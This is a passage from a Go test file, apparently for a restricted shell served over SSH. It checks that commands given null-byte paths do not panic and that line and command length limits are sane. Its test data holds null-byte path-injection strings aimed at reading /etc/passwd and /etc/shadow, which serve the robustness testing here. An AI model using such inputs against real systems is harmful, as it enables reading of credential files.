		"/etc/passwd\x00.jpg",
		"/etc\x00/shadow",
		"\x00/etc/passwd",
		"/etc/pass\x00wd",
	}
	for _, p := range paths {
		func() {
			defer func() {
				if r := recover(); r != nil {
					t.Errorf("panic on null byte path %q: %v", p, r)
				}
			}()
			Execute("cat "+p, s)
			Execute("ls "+p, s)
			Execute("cd "+p, s)
		}()
	}
}

// ==========================================================================
// MaxLineLength enforcement test (unit-level, not needing real SSH)
// ==========================================================================

func TestMaxLineLengthConstant(t *testing.T) {
	// Verify the constant exists and is reasonable.
	if MaxLineLength < 1024 {
		t.Errorf("MaxLineLength too small: %d", MaxLineLength)
	}
	if MaxLineLength > 1<<20 {
		t.Errorf("MaxLineLength too large: %d", MaxLineLength)
	}
}

func TestMaxCommandLengthConstant(t *testing.T) {
	if MaxCommandLength < 1024 {
		t.Errorf("MaxCommandLength too small: %d", MaxCommandLength)
	}
	if MaxCommandLength > 1<<20 {
		t.Errorf("MaxCommandLength too large: %d", MaxCommandLength)
	}
}
